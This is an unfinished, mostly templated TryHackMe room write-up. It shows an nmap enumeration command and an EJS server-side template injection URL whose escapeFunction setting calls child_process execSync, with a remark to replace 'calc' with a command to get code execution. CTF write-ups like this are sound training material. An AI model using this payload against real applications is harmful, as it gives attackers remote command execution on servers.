---
layout: post
title: "[Room Name] Writeup"
date: YYYY-MM-DD
categories: [TryHackMe]
tags: [writeup]
---

Technical overview for the [Room Name] TryHackMe room. Room here: [room url]

## Enumeration

Nmap:
```bash
nmap -sV -sC -T4 -p- <TARGET_IP>
```

```
PORT   STATE SERVICE VERSION
...
```

Findings:
 * Port X is running ...
 * Port X is running ..., let's look into this

## Looking for Exploits

...

## Exploitation


I opened it up in burp, and found this:

<img width="1537" height="462" alt="image" src="https://github.com/user-attachments/assets/69525f88-00ed-4ac6-8d30-94eec4975bbf" />

With a nginx internal and something trying to load a settings.ejs file, I looked up ".ejs SSTI nginx" taking me to [this site](https://github.com/mde/ejs/issues/735)

Seems like we can use:

`http://127.0.0.1:3000/?name=John&settings[view options][client]=true&settings[view options][escapeFunction]=1;return global.process.mainModule.constructor._load('child_process').execSync('calc');`

But change `calc` to a cmd. 

<img width="742" height="172" alt="image" src="https://github.com/user-attachments/assets/ffb87c7d-440b-4d8f-88a5-fc9c60b79322" />

and

finish later ig


...

## Finding Flags

```bash
find . -name user.txt
cat ./path/to/user.txt
THM{...}

find . -name root.txt
cat ./path/to/root.txt
THM{...}
```

## Notes

- CVE reference (if applicable): 
- Additional resources:

Thank you for reading!
